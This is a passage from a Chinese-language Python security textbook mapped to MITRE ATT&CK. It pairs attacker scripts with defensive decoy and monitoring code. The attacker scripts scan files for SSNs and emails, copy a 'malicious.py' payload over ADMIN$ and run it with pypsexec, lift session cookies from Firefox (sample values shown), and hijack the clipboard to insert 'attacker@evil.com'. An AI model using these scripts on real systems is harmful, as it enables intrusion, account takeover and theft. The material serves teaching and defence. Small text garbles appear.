敏感且有价值的数​​据可以有多种不同的形式。其中一些类型的数据比其他数据更容易在文件中被检测到。

正则表达式对于检测个人身份信息（PII）和文件中的其他有价值数据非常宝贵，但它们在易于定义数据格式的结构化数据上效果最佳。示例包括：

- **电话号码：** 在一个国家或地区内，电话号码遵循固定格式，这使得为它们定义正则表达式变得容易。例如，美国电话号码通常写为 `(123) 456-7890`，括号、空格和破折号可有可无。

- **政府标识符：** 政府 ID 号码也遵循固定格式。例如，美国社会安全号码（SSN）写为 `123-45-6789`。

- **电子邮件地址：** 编写匹配所有有效电子邮件地址的正则表达式很困难，但大多数电子邮件地址不会挑战边界。这使得编写在大多数情况下都能工作的正则表达式成为可能。

`FileDiscovery` 中的 `regexes` 变量包含美国电话号码、SSN 和电子邮件地址的正则表达式。`findPII()` 函数将从文件中提取的数据块，并遍历这些正则表达式以查看是否有匹配项。

### 解析不同的文件格式

数据可以以多种形式存储在计算机上。虽然 `.txt` 和 `.docx` 文件具有许多相同的功能，但它们的文件格式非常不同。`findFiles()` 函数使用 `os.walk` 搜索目录，并将发现的任何文本或 Microsoft Word 文件发送出去，使用正则表达式读取和测试 PII。

对于文本文件，提取其内容很容易。Python 具有内置的文件读取功能，允许将文件内容读取到变量中并发送进行分析。

另一方面，Microsoft Office 文件更难解析。从本质上讲，`.docx` 或 `.xlsx` 文件实际上是一个包含几个不同文件的压缩存档。

对于 `.docx` 文件，代码提取压缩存档并访问 `word` 文件夹中名为 `document.xml` 的文件。此文件包含文件的文本内容，借助 Python 的 `zipfile` 模块，可以提取和分析其中的 PII。

**136**

**第 8 章** ■ **执行发现**

### 运行代码

`FileDiscovery.py` 文件旁边应该有一个名为 `Documents` 的文件夹。这包含几个 `FileDiscovery` 将搜索有价值数据的虚假文件。

运行代码应该会产生类似以下的结果：

```
>python FileDiscovery.py

C:\Users\hepos\Documents\Resume.docx
fake@gmail.com
(123)-456-7890OUN
(987)-654-3210
123-45-6789
```

如所示，代码成功识别了诱饵文件中包含的电子邮件地址、电话号码和 SSN。这些信息可用于未来的欺诈活动或在暗网上出售。

### 创建蜜罐文件和文件夹

访问包含有价值和敏感数据的文件本身并不是可疑或恶意的活动。事实上，这是许多员工日常工作的一部分。

监控系统上任何包含敏感数据的文件的访问尝试将产生大量的误报检测。更好的方法是监控可能与合法文件同时被访问的诱饵内容。

#### 监控诱饵内容

可以通过几种不同的方式监控对文件的访问。一种选择是跟踪与文件关联的时间戳。

**MonitorDecoyContent.py**

```
import pathlib

def getTimestamps(filename):
    fname = pathlib.Path(filename)
    stats = fname.stat()
    if not fname.exists(): # File deleted
        return []
    return(stats.st_ctime,stats.st_mtime,stats.st_atime)

def checkTimestamps(filename,create,modify,access):
    stats = getTimestamps(filename)
    if len(stats) == 0:
        return False # File deleted
    (ctime,mtime,atime) = stats
    if float(create) != float(ctime):
        return False # File creation time is incorrect
    elif float(modify) != float(mtime):
        return False # File modify time is incorrect
    elif float(access) != float(atime):
        return False # File access time is incorrect
    return True

def checkDecoyFiles():
    with open("decoys.txt","r") as f:
        for line in f:
```


 
 ```python
vals = line.rstrip().split(",")
```

```python
if not checkTimestamps(vals[0],vals[1],vals[2],vals[3]):
```

```python
print("%s has modified attributes." % vals[0])
```

```python
checkDecoyFiles()
```

所示的代码示例 `MonitorDecoyContent` 旨在监控列在 `decoys.txt` 中的一组文件。当这些诱饵文件被创建时，它们的创建时间、修改时间和访问时间也被记录在 `decoys.txt` 中。

当运行 `MonitorDecoyContent` 时，它使用 `pathlib` 模块来访问与每个文件关联的统计信息。在这些统计信息中，包括文件的创建时间、修改时间和访问时间。在 `checkTimestamps` 函数中，这些值会与记录的值进行比较。如果某个文件的存储值与计算值不匹配，程序就会报告该文件已被篡改。

#### 创建诱饵内容

在我们使用存储的时间戳来监控诱饵文件是否被篡改之前，我们需要生成这些存储的时间戳。这里的代码示例 `CreateDecoyContent.py` 就是用来完成这个任务的：

**`CreateDecoyContent.py`**

```python
import pathlib

def getTimestamps(filename):
    fname = pathlib.Path(filename)
    stats = fname.stat()
    if not fname.exists(): # File deleted
        return []
    return(stats.st_ctime,stats.st_mtime,stats.st_atime)

def createDecoyFiles(filenames):
    with open("decoys.txt","w") as f:
```

*续*

**138**

**第 8 章** ■ **执行发现**

*(续)*

```python
        for file in filenames:
            (ctime, mtime, atime) = getTimestamps(file)
            f.write("%s,%s,%s,%s\n" % (file,ctime,mtime,atime))
decoys = [r"Documents\clients.csv",r"Documents\Resume.docx"]
createDecoyFiles(decoys)
```

该代码示例使用与前面示例相同的 `getTimestamps` 函数来收集各种文件的时间戳数据。这些数据为 `FileDicovery.py` 检查的相同文件收集，并存储在 `decoys.txt` 文件中。

### 运行代码

要创建一组基线时间戳，请运行 `CreateDecoyContent`。之后，运行 `MonitorDecoyContent` 应该不会产生任何输出：

```
>python MonitorDecoyContent.py
```

由于自基线创建以来这些文件未被访问过，因此未检测到任何篡改。现在，运行 `FileDiscovery`，它将访问作为诱饵内容被跟踪的两个文件。之后运行 `MonitorDecoyContent` 应该会产生以下输出：

```
>python MonitorDecoyContent.py
Documents\clients.csv has modified attributes.
Documents\Resume.docx has modified attributes.
```

如所示，两个文件都具有已修改的属性。这是因为它们的访问时间戳不再正确。

`MonitorDecoyContent` 为检测访问诱饵文件的尝试提供了一些能力，但它不是一个完美的解决方案。通过 timestomping（时间戳篡改），可以将时间戳重置为其原始值。然而，该文件可以检测访问敏感数据的简单尝试。

## 小结

在本章中，我们探讨了攻击者可以在目标环境中执行发现的一些方式。代码示例展示了如何使用 Python 代码来自动化和简化发现过程。

本章的前半部分侧重于用户账户发现。攻击代码收集了关于用户账户的易于访问的数据，防御代码则监控了诱饵账户和特权账户的登录尝试。

**第 8 章** ■ **执行发现 139**

第二个攻击代码示例展示了如何使用 Python 通过正则表达式和文件解析在文件系统中搜索数据。

这些探测活动可以使用诱饵文件来检测，当攻击者访问这些文件时会发出警报。

## 建议练习

1. Windows 特殊登录事件的事件日志包括与目标账户关联的权限。修改 `DetectAdminLogin.py` 以也收集这些信息。

2. Windows 操作系统上的许多文件是 UTF-16LE 编码而非 UTF-8 编码。更新 `FileDiscovery.py` 以支持这两种编码。

3. `FileDiscovery.py` 包含几种敏感数据的正则表达式。为其他结构良好的数据类型（如支付卡数据）开发正则表达式，并将其集成到代码中。

4. 目前，`FileDiscovery.py` 仅处理几种文件类型。扩展解析器以包含其他常见文件类型。

![图片 47](img/index-163_1.png)

# 第 9 章

# 横向移动

到目前为止，MITRE ATT&CK 的各个阶段主要侧重于在目标系统上获得初始立足点并收集可用信息。在本章中，我们开始研究如何扩展这个立足点，并通过目标网络进行横向移动，以实现我们的总体目标。

横向移动是 MITRE ATT&CK 框架中最小的战术之一。如图 9.1 所示，它有 9 种技术和总共 18 个子技术。

**图 9.1：** MITRE ATT&CK：横向移动

**141**

**142**

**第 9 章** ■ **横向移动**

在本章中，我们将重点介绍远程服务和使用替代认证材料技术。更具体地说，我们将研究如何使用 Python 来利用 Windows 上的网络文件共享，以及从浏览器中窃取 Web 会话 Cookie。

本章的代码示例存档可在 [`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity) 找到，包含以下示例代码文件：

- `RemoteServices.py`
- `DetectSMB.py`
- `WebSessionCookieHijack.py`
- `CreateFakeCookie.py`
- `DetectDecoyCookies.py`

## 远程服务

存在多种不同的远程服务，为用户提供对其系统的远程访问。其中一些服务旨在远程控制计算机，例如 RDP 和 SSH。其他服务旨在提供对某些功能或文件的访问。

Windows 网络共享旨在提供对系统上文件的远程访问。虽然 Windows 计算机上的任何文件夹都可以设置为通过网络共享，但某些共享是默认存在的。这些管理共享为授权访问它们的用户提供了广泛的访问权限。

### 利用 Windows 管理共享

Windows 管理共享旨在让系统管理员能够完全远程访问计算机的文件系统。管理共享允许管理员访问、编辑和执行远程机器上的文件。

**`RemoteServices.py`**

```python
import os,winreg,shutil
from pypsexec.client import Client

def accessAdminShare(computerName,username,executable):
    remote = r"\\"+computerName+"\Admin$"
    local = "Z:"
    remotefile = local + "\\"+executable
    os.system("net use "+local+" "+remote + " /USER:"+username)
    shutil.copy(executable,remotefile)
    os.system("net use "+local+" /delete")

timeout = 1

def executeRemoteScript(computerName,username,password,exe,args):
    c = Client(computerName,username=username,password=password)
    c.connect()
    try:
        c.create_service()
        stdout,_,_ = c.run_executable(exe,arguments=args,timeout_seconds=timeout)
        print(stdout)
    finally:
        c.remove_service()
        c.disconnect()

computerName = ""
username = ""
password = ""
accessAdminShare(computerName,username,r"malicious.py")
executeRemoteScript(computerName,username,password,"cmd.exe","pwd")
```

代码示例 `RemoteService.py` 利用 Windows 管理共享进行横向移动。运行该代码需要访问目标系统上的管理员级别账户。这可以通过受损的凭据或访问具有管理员权限的域级别账户来实现。

#### 启用对管理共享的完全访问

Windows 管理共享仅对被列为本地管理员组成员的用户可访问。然而，默认情况下，远程访问文件共享的本地管理员不会由于 Windows 用户访问控制（UAC）远程限制而拥有完全管理员级别的访问权限。


 
位于 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System` 的 Windows 注册表值管理这些限制。如果 `LocalAccountTokenFilterPolicy` 值设置为 `1`，则启用对管理共享（包括管理员级别权限）的完全访问权限。

以下代码片段启用对本地计算机的远程管理员级别访问：

```
reg = winreg.HKEY_LOCAL_MACHINE

regpath="SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"

winreg.ConnectRegistry(computerName,winreg.HKEY_LOCAL_MACHINE)
key = winreg.OpenKey(reg,regpath,0,access=winreg.KEY_WRITE)
winreg.SetValueEx(key,"LocalAccountTokenFilterPolicy",0,
winreg.REG_DWORD,1)
```

## 需要重启

运行此代码需要管理员级别权限（即管理员命令提示符），因为它需要修改 `HKEY_LOCAL_MACHINE` 注册表配置单元中的值，该配置单元包含整个系统的配置信息。代码执行后，需要重新启动才能生效。

Windows 管理共享名为 `ADMIN$`，以 `$` 结尾。这表明它是一个隐藏共享，不会在网络共享的远程扫描中显示。但是，可以使用 `net share` 命令在本地计算机上列出活动共享，如下所示：

```
>net share

Share name Resource Remark
-------------------------------------------------------------------------------
C$       C:\                            Default share
IPC$                                    Remote IPC
ADMIN$   C:\WINDOWS                     Remote Admin
The command completed successfully.
```

如图所示，本地计算机有三个活动的隐藏共享：`C$`、`IPC$` 和 `ADMIN$`。具有必要权限的管理员可以远程访问这些共享。

#### 通过管理共享传输文件

Windows 管理共享——以及任何网络共享——可以由具有正确权限的用户映射到本地计算机上的驱动器号。这使得它可以像计算机上的任何其他驱动器一样被访问。

`accessAdminShare` 函数使用 `os.system` 和 `net use` 命令将目标共享映射到驱动器号 `Z:`。执行此操作后，它将一个名为 `malicious.py` 的 Python 文件复制到该共享，然后取消映射共享驱动器。

#### 在管理共享上执行命令

`net use` 命令允许在远程计算机上访问或复制文件。使用 `psexec` 或 Python 的 `pypsexec` 模块，还可以在远程计算机上运行命令。

`executeRemoteScript` 函数运行用户提供的命令。在这种情况下，该命令启动 `cmd.exe` 并运行 `pwd` 命令以打印远程系统上的当前工作目录。

### 运行代码

`RemoteServices.py` 使用管理共享，因此需要管理员级别权限。在管理员命令提示符中，运行代码应产生类似以下的结果：

```
>python RemoteServices.py

The command completed successfully.

Z: was deleted successfully.

b'Microsoft Windows [Version 10.0.18363.1500]\r\n(c) 2019 Microsoft Corp oration. All rights reserved.\r\n\r\nC:\\WINDOWS\\system32>'
```

前两个输出语句对应于 `os.system` 的调用。第一个表示成功连接到 `Admin$` 共享并将其映射到本地驱动器号 `Z:`。文件传输没有输出，表明它已成功。最后，第二个输出语句表示与远程共享的连接已成功关闭。

最后一个输出语句来自使用 `pypsexec` 在远程系统上运行 `pwd` 命令。响应包含 `cmd.exe` 的横幅消息，后跟当前目录（`C:\Windows\System32`）。

### 防御者的管理共享管理

在上一节中，我们探讨了 Windows 管理共享——以及通过网络共享的任何文件夹——如何可能被攻击者滥用。在本节中，我们将研究检测此行为的潜在技术。

防止这些共享文件夹被滥用的最简单对策是完全禁用它们。如果这不是一个选项，可以通过查看网络流量来监控它们是否被滥用。

对网络共享的远程访问使用服务器消息块（SMB）协议执行。通过监控网络内的 SMB 流量，可以检测这些共享目录的潜在滥用。

#### DetectSMB.py

```
from scapy.all import *
import re,struct

def processPacket(p):
    if not p.haslayer(SMB2_Header):
        return
    cmd = p[SMB2_Header].Command
    if cmd in [1280]:
        d = p[Raw].load.decode("utf-16")
        matches = re.findall("[ -~]*[.][ -~]*",d)
        if matches:
            print("File operation detected: %s" % matches)
    elif cmd == 256:
        load = p[Raw].load
        try:
            ind = load.index(bytes("NTLMSSP","utf-8"))
        except:
            return
        if ind > -1 and load[ind+8] == 3:
            nameLen = struct.unpack("<h",load[ind+36:ind+38])[0]
            offset = ind+struct.unpack("<hh",load[ind+40:ind+44])[0]
            username = load[offset:offset+nameLen].decode("utf-16")
            print("Account access attempt: %s" % username)

sniff(offline="SMB.pcapng",prn=processPacket)
```

代码示例 `DetectSMB.py` 使用 `scapy` 监控网络中的 SMB 流量。然后可以解析此流量以获取有关 SMB 使用方式的有用信息。

#### 监控文件操作

`RemoteServices` 采取的第一个操作是将文件上传到管理共享。图 9.2 显示了 Wireshark 中包含文件操作的示例数据包。

在图中，`Command` 的值为 `0x5`，这是文件创建的代码。但是，这存储为 16 位小端值（`05 00`）。`scapy` 将其误读为大端值，因此在查看 SMB2 标头中的 `Command` 值时，值 `1280` 表示创建命令。

在图中，我们还看到会话期间正在创建的文件的名称：`malicious.py`。虽然这在 Wireshark 中被清晰地分解出来，但 `scapy` 不会这样做。但是，我们仍然可以在数据包负载（`p[Raw].load`）中访问请求的主体。

此负载的内容 e 的内容以 UTF-16 编码，因此解码它会产生我们可以搜索的 ASCII 字符串。使用正则表达式，我们可以搜索看起来像文件名的内容，如果找到则打印它。

使用的正则表达式是 `[ -~]*[.][ -~]*`。这搜索一系列可打印字符、一个点和另一系列可打印字符。在 ASCII 中，空格是第一个可打印字符，波浪号（`~`）是最后一个， truncated

 
如果该索引为非负数（意味着字符串存在），且其后的字节值为 3（表明这是一个 NTLM 认证消息），则我们开始搜索用户名。

在 NTLMSSP 结构中，用户名字段长度位于 NTLMSSP 标记后 36 字节处，用户名偏移量位于其后 40 字节处。调用 `struct` 将这些值从小端序转换为大端序，得到 Wireshark 抓包中显示的 12 和 120 这两个值。

利用该偏移量和长度，我们可以从数据包载荷中提取用户名。与其他值一样，这也是 UTF-16 编码的，因此在打印前需要对其进行解码。

### 运行代码

`DetectSMB` 当前配置为处理 `SMB.pcapng` 中的流量捕获。

在与该数据包捕获文件相同的文件夹中运行代码，将产生类似以下的结果：

```
>python DetectSMB.py

Account access attempt: Howard

File operation detected: ['malicious.py']

File operation detected: ['malicious.py']

File operation detected: ['Desktop.ini']

File operation detected: ['malicious.py8']

File operation detected: ['AutoRun.inf']

File operation detected: ['malicious.py']

File operation detected: ['malicious.py']

Account access attempt: Howard
```

这些结果显示了文件操作的认证以及后续的命令。此外，多次文件操作显示为 `malicious.py` 以及其他文件在远程系统上被创建。

## 使用替代认证材料

对系统进行认证的标准方式是通过用户名和密码、智能卡和 PIN 码等。然而，这些认证方式可能较为繁琐，因此在初始认证后，许多系统使用替代认证材料来存储已认证用户的会话状态。

这些替代认证介质的例子包括哈希值、Kerberos 票据、访问令牌和 Web 会话 Cookie。在本节中，我们将介绍如何使用 Python 从浏览器缓存中提取会话 Cookie。

### 收集 Web 会话 Cookie

Web 会话 Cookie 旨在使网站更易于使用。浏览器可以存储认证信息，并将其与后续请求一起发送，而不是要求用户对网站的每个页面或每个会话重新进行认证。

#### WebSessionCookieHijack.py

```python
import sqlite3,os

profile = ""
username = ""

firefoxPath = os.path.join(
    "C:\\Users",
    username,
    "AppData\\Roaming\\Mozilla\\Firefox\\Profiles", profile,
    "cookies.sqlite")

conn = sqlite3.connect(firefoxPath)
c = conn.cursor()
c.execute("SELECT * FROM moz_cookies")
data = c.fetchall()

# Source: https://embracethered.com/blog/posts/passthecookie/

cookies = {
    ".amazon.com": ["aws-userInfo", "aws-creds"],
    ".google.com": ["OSID", "HSID", "SID", "SSID", "APISID", "SAPISID", "LSID"],
    ".microsoftonline.com": ["ESTSAUTHPERSISTENT"],
    ".facebook.com": ["c_user","cs"],
    ".onelogin.com": ["sub_session_onelogin.com"],
    ".github.com": ["user_session"],
    ".live.com": ["RPSSecAuth"],
    ".fake.com": ["name"]
}

for cookie in data:
    for domain in cookies:
        if cookie[4].endswith(domain) and cookie[2] in cookies[domain]:
            print("%s %s %s" % (cookie[4], cookie[2],cookie[3][:20]))
```

在系统上存储认证信息的问题在于，它可能被攻击者访问。代码示例 `WebSessionCookieHijack.py` 从 Firefox 缓存中收集特定的会话 Cookie。这些 Cookie 随后可用于未经授权访问用户账户。

#### 访问 Web 会话 Cookie

Firefox 在单个 Windows 用户账户内支持多个不同的用户配置文件。每个配置文件的 Cookie 单独存储，因此需要知道目标配置文件的名称。配置文件名称可以通过在 Firefox 搜索栏中输入 `about:profiles` 找到，或者在 Windows 的用户目录中访问 `AppData\Roaming\Mozilla\Firefox\Profiles\` 找到。

与之前讨论的 Google Chrome 密码类似，Firefox 将 Cookie 信息存储在 SQLite 数据库中。在 Windows 上，该数据库位于 `C:\Users\<Username>\AppData\Roaming\Mozilla\Firefox\Profiles\<profile>\cookies.sqlite`。

与 Chrome 密码不同，Firefox 中的 Cookie 未加密存储。

使用 Python 的 `sqlite3` 库，可以连接到 Cookie 数据库，并通过查询 `SELECT * FROM moz_cookies` 提取所有 Cookie。

`moz_cookies` 表包含多个列，但最重要的包括：

- `name`：Cookie 的名称（`cookie[2]`）
- `value`：Cookie 的值（`cookie[3]`）
- `host`：Cookie 使用的域（`cookie[4]`）

由于系统上可能存储大量 Cookie，代码重点关注高价值 Cookie，例如与社交媒体和云服务相关的 Cookie。这些 Cookie 的域和名称包含在 `cookies` 字典中。

从 SQLite 数据库提取数据后，代码遍历 Cookie 并检查每个是否为高价值目标 Cookie。如果是，则打印该 Cookie 的域、名称和值。

### 运行代码

出于显示目的，代码当前设置为仅打印每个 Cookie 的前 20 个字符。如需更改，请修改相应设置，然后运行代码以产生类似以下的结果：

```
>python WebSessionCookieHijack.py

chat.google.com OSID BQgWWRGwUyEkwJNicPt-
.google.com SID BAgWWb29tpC0_DjNLPFd
.google.com HSID AoH7krPaaCt1LVLIZ
.google.com SSID AKM3y4PcbtdnPdFMi
.google.com APISID WtE8yWFcVuokp6Vh/A6V
.google.com SAPISID q4UraZEf7oSoZnXj/AoR
mail.google.com OSID BAgWWd3i_M8YbRT_QMrm
admin.google.com OSID BAgWWfjxf6Vdgg7QF3YO
accounts.google.com LSID ah|doritos|o.admin.g
mail-settings.google.com OSID BAgWWWlZV28xKaIcutMD
myaccount.google.com OSID BAgWWR84VZHw67ibFhWX
calendar.google.com OSID BQgWWcHNLjZW3o3l4vID
.amazon.com aws-userInfo %7B%22arn%22%3A%22ar
.signin.aws.amazon.com aws-creds LYvIj64cpu3CO-FaNQiA
us-east-2.console.aws.amazon.com aws-creds eyJ2IjoyLCJlIjoiZ2El
us-east-2.console.aws.amazon.com aws-creds eyJ2IjoyLCJlIjoia1ow
phd.aws.amazon.com aws-creds eyJ2IjoyLCJlIjoiYWIz
.login.microsoftonline.com ESTSAUTHPERSISTENT 0.AW8ATyT-JA6J70a-L6
```

示例输出显示系统上存在多个高价值目标 Cookie。这些 Cookie 随后可被插入到对这些服务的请求中，以账户所有者的身份登录。

### 创建欺骗性 Web 会话 Cookie

Cookie 是许多网站正常运行的合法组成部分，因此在某些情况下限制或消除其使用并不可行。另一种解决方案是监控这些 Cookie 是否被攻击者访问和滥用。

#### 创建诱饵 Cookie

如果频繁使用 Firefox，监控对 Firefox Cookie 数据库文件的访问是不可持续的。然而，通过创建诱饵 Cookie 并监控其使用情况，可以检测攻击者是否在访问和滥用它们。

#### CreateFakeCookie.py

```python
import os,sqlite3,time
from datetime import datetime,timedelta

user = ""
profile = ""

firefoxPath = os.path.join(
    "C:\\Users",
    user,
    "AppData\\Roaming\\Mozilla\\Firefox\\Profiles", profile,
    "cookies.sqlite")

def createFakeCookie(name,value,host,path):
    exp = datetime.now()+timedelta(weeks=4)
    expiry = time.mktime(exp.timetuple())
    dt = datetime.now()
    lastAccessed = time.mktime(dt.timetuple())*1e6+dt.microsecond
    creationTime = time.mktime(dt.timetuple())*1e6+dt.microsecond
    query = "INSERT INTO moz_cookies ('name','value','host','path',\
'expiry','lastAccessed','creationTime','isSecure','isHttpOnly',\
'schemeMap') VALUES ('%s','%s','%s','%s','%d','%d','%d','%d',\
'%d','%d');" % (name,value,host,path,expiry,lastAccessed,\
creationTime,0,0,2)
```


 
 ```python
conn = sqlite3.connect(firefoxPath)

c = conn.cursor()

c.execute(query)

conn.commit()

c.close()

return
```

`createFakeCookie("name","ASDF",".fake.com","/")` 代码示例 `CreateFakeCookie.py` 将欺骗性 Cookie 插入 Firefox 的数据库。执行此操作的第一步是识别 `moz_cookies` 表中的列。这可以通过以下代码实现：

```python
conn = sqlite3.connect(firefoxPath)

c = conn.cursor()

res = c.execute("SELECT name FROM PRAGMA_TABLE_INFO('moz_cookies');") res.fetchall()[

('id',),

('originAttributes',),

('name',),

('value',),

('host',),

('path',),

('expiry',),

('lastAccessed',),

('creationTime',),

('isSecure',),

('isHttpOnly',),

('inBrowserElement',),

('sameSite',),

('rawSameSite',),

('schemeMap',)]
```

在这些值中，`name`、`value` 和 `host` 是最重要的设置项。

其他一些值具有可接受的默认值，而另一些则默认值为 `Null`。

`createFakeCookie` 函数创建并将伪造的 Cookie 插入 Mozilla 的 Cookie 数据库。`name`、`value` 和 `host` 作为参数提供，代码使用 `datetime` 和 `time` 模块计算所需的时间戳。

其余值设置为 `moz_cookies` 表中的常见值。

## 第 9 章 ■ 横向移动 153

在定义将 Cookie 插入表的查询后，使用 Python 的 `sqlite3` 模块执行该查询。如果成功，应该存在域名为 `.fake.com`、名称为 `name`、值为 `ASDF` 的 Cookie。

#### 监控诱饵 Cookie 的使用

就其本身而言，欺骗性 Cookie 只会浪费攻击者的时间，因为他们试图使用假 Cookie 登录在线服务。然而，这些 Cookie 也可用于检测攻击者是否访问了 Firefox 的 Cookie 缓存。

##### DetectDecoyCookies.py

```python
from scapy.all import *

from scapy.layers.http import *

decoy_domains = [".fake.com"]

def processHTTP(p):

if p.haslayer(HTTPRequest):

if p[HTTPRequest].Cookie:

host = p[HTTPRequest].Host.decode()

decoy = [host.endswith(d) for d in decoy_domains]

if True in decoy:

print("Request to decoy domain %s from %s" %

(host,p[IP].src))

sniff(offline="decoyCookie.pcap",prn=processHTTP)
```

代码示例 `DetectDecoyCookies.py` 使用 `scapy` 监控网络流量中已知的诱饵 Cookie。如果 HTTP 请求包含 Cookie，则将关联的主机名与诱饵域列表进行比对。

如果请求是针对带有诱饵 Cookie 的域，则打印主机名和客户端 IP 地址。如果检测到任何内容，这意味着与诱饵 Cookie 存储在同一 Firefox Cookie 缓存中的任何其他 Cookie 也可能已受到损害。

### 运行代码

在使用 `CreateFakeCookie.py` 创建假 Cookie 之前，编辑代码以设置 `username` 和 `profile` 变量。设置好 `username` 和 `profile` 后，运行 `CreateFakeCookie.py`。如果没有输出，则代码运行正确。

要查看修改后的 Cookie 的结果，请再次运行 `WebSessionCookieHijack.py`。这应该会产生类似于以下的输出：

```
>python WebSessionCookieHijack.py

chat.google.com OSID BQgWWRGwUyEkwJNicPt-

.google.com SID BAgWWb29tpC0_DjNLPFd

*Continues*
```

**154**

## 第 9yne 章 ■ 横向移动

*(续)*

```
.google.com HSID AoH7krPaaCt1LVLIZ

.google.com SSID AKM3y4PcbtdnPdFMi

.google.com APISID WtE8yWFcVuokp6Vh/A6V

.google.com SAPISID q4UraZEf7oSoZnXj/AoR

mail.google.com OSID BAgWWd3i_M8YbRT_QMrm

admin.google.com OSID BAgWWfjxf6Vdgg7QF3YO

accounts.google.com LSID ah|doritos|o.admin.g

mail-

settings.google.com OSID BAgWWWlZV28xKaIcutMD

myaccount.google.com OSID BAgWWR84VZHw67ibFhWX

.amazon.com aws-

userInfo %7B%22arn%22%3A%22ar

calendar.google.com OSID BQgWWcHNLjZW3o3l4vID

.login.microsoftonline.com ESTSAUTHPERSISTENT 0.AW8ATyT- JA6J70a- L6

.fake.com name ASDF
```

我们看到域 `.fake.com` 存在一个 Cookie。这是我们的代码生成的伪造 Mozilla Cookie。此 Cookie 最终会过期，但也可以通过将适当的 `username` 和 `profile` 添加到 `CookieCleanup.py` 并运行它来移除。

现在，尝试在 `decoyCookie.pcap` 文件所在的同一目录中运行 `DetectDecoyCookies`。它应该产生以下结果：

```
>python DetectDecoyCookies.py

Request to decoy domain www.fake.com from 192.168.50.209
```

如所示，检测到包含诱饵 Cookie 的 HTTP 请求。

然而，由于此数据仅对未加密请求可见，因此该代码仅适用于 HTTP 流量，或在使用 SSL 检查拦截和检查 Web 代理上的未加密流量时有效。

## 小结

横向移动通常是实现攻击者活动目标的重要组成部分。在本章中，我们探讨了如何利用网络文件共享和 Web 会话 Cookie 进行横向移动。

第一个代码示例展示了如何使用 Python 和 SMB 协议将恶意文件上传到远程共享并在远程系统上执行命令。相应的防御代码监控网络流量以寻找这些活动的迹象。

本章的其余部分讨论了浏览器 Cookie 缓存。使用 Python 代码从 Firefox 的 Cookie 缓存中提取 Cookie，并将欺骗性 Cookie 插入缓存，以及监控网络流量以发现其使用情况。

## 第 9 章 ■ 横向移动 155

## 建议练习

1. `RemoteServices.py` 将恶意代码上传到网络共享。修改代码以在目标系统上运行此文件。

2. 编写代码以检测正在运行共享驱动器中保存的可执行文件的进程。

3. 目前，`DetectSMB` 仅监控文件创建流量。修改代码以跟踪其他文件操作。

4. `WebSessionCookieHijack.py` 从 Firefox 提取 Web 会话 Cookie。扩展代码以从其他浏览器（如 Google Chrome）提取 Cookie。

![图片 51](img/index-179_1.png)

# 第

# 10

# 章

# 收集情报

数据收集是许多类型网络攻击活动的重要组成部分。它是数据泄露的主要目标，对于定向勒索软件攻击至关重要，并且可以帮助实现鱼叉式网络钓鱼和账户接管攻击。

MITRE ATT&CK 框架在其收集战术中涵盖了收集有用情报的各种方法。图 10.1 显示了该战术的 17 种技术。

**图 10.1：** MITRE ATT&CK：收集

**157**

## 第 10 章 ■ 收集情报

这些技术涵盖了情报收集的两个方面：收集数据的方法，以及自动化收集或为数据外泄做准备的过程。本章重点介绍第一类中的两种技术：剪贴板数据和电子邮件收集。

本章的代码示例存档可在 [`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity) 找到，包含以下示例代码文件：

- `ModifyClipboard.py`
- `MonitorClipboard.py`
- `LocalEmailFiles.py`
- `FindEmailArchives.py`

## 剪贴板数据

对于许多人来说，系统剪贴板对其使用计算机至关重要。将数据从一个位置复制并粘贴到另一个位置的能力提高了效率，并有助于减少因打字错误造成的错误。

因此，系统剪贴板通常携带敏感信息。通过监控剪贴板，攻击者可以识别计算机上的有价值数据，而无需搜索整个文件系统。此外，通过修改剪贴板的内容，可能可以通过将复制到剪贴板的电子邮件或加密货币地址替换为攻击者的地址来窃取额外的数据甚至金钱。

### 从剪贴板收集数据

从任何应用程序访问系统剪贴板都是可能的。它被设计为一种系统资源，这使其既极其有用又可能具有危险性。

#### ModifyClipboard.py

```python
import win32clipboard,re

from time import sleep

attacker_email = "attacker@evil.com"
```


 
 ```
emailregex = '^[a-z0-9]+[\._]?[a-z0-9]+[@]\w+[.]\w{2,3}$'

while True:
    win32clipboard.OpenClipboard()
    data = win32clipboard.GetClipboardData().rstrip()
    if (re.search(emailregex,data)):
        win32clipboard.EmptyClipboard()
        win32clipboard.SetClipboardText(attacker_email)
    win32clipboard.CloseClipboard()
    sleep(1)
```

## 第 10 章 ■ 收集情报 159

代码示例 `ModifyClipboard.py` 旨在利用剪贴板进行数据收集。它监控剪贴板中的特定类型数据，然后将复制的值替换为攻击者选定的值。

#### 访问 Windows 剪贴板

Python 的 `win32clipboard` 模块提供了读取和修改 Windows 剪贴板中存储数据的能力。`ModifyClipboard` 使用该模块中的几个函数来实现其目标，包括以下内容：

- `OpenClipboard`：此函数打开剪贴板以进行读取或编辑，并阻止对剪贴板内容的修改，直到调用 `CloseClipboard`。
- `GetClipboardData`：此函数读取剪贴板的内容。格式取决于剪贴板内容的格式（文本、文件、图像等）。
- `EmptyClipboard`：此函数清空剪贴板的内容，并将所有权分配给打开剪贴板的窗口。
- `SetClipboardText`：此函数将提供的文本放入剪贴板。
- `CloseClipboard`：此函数关闭剪贴板，允许其他窗口访问它。

通过定期使用 `GetClipboardData` 轮询剪贴板内容，攻击者可以确定感兴趣的数据是否已存储在剪贴板上。如果是这样，`ModifyClipboard` 会将该数据替换为攻击者提供的版本。

#### 替换剪贴板数据

实现这一目标的第一步是确定剪贴板上的数据是否对攻击者感兴趣。在代码示例中，`ModifyClipboard` 查找与简单电子邮件地址正则表达式匹配的数据。

如果剪贴板包含电子邮件地址，该地址将被替换为攻击者的电子邮件地址。虽然这个电子邮件地址显然是伪造的（`attacker@email.com`），但攻击者可以使用一个外观相似的地址来避免被发现。

例如，将任何带有 `company.com` 域名的电子邮件地址替换为 `cornpany.com` 域名的地址，发送者不太可能注意到。

如果攻击者拥有 `cornpany.com` 域名，他们可以配置邮箱接受所有来自 `@company.com` 地址的邮件，确保收到任何意外发送给他们的消息。

## 160

## 第 10 章 ■ 收集情报

### 运行代码

在终端中，运行 `ModifyClipboard.py`。然后，复制看起来像电子邮件地址的数据（例如 `manager@company.com`）。

复制数据后，粘贴复制的数据。如果代码运行正常，粘贴结果应该是 `attacker@email.com`。

### 防御者的剪贴板管理

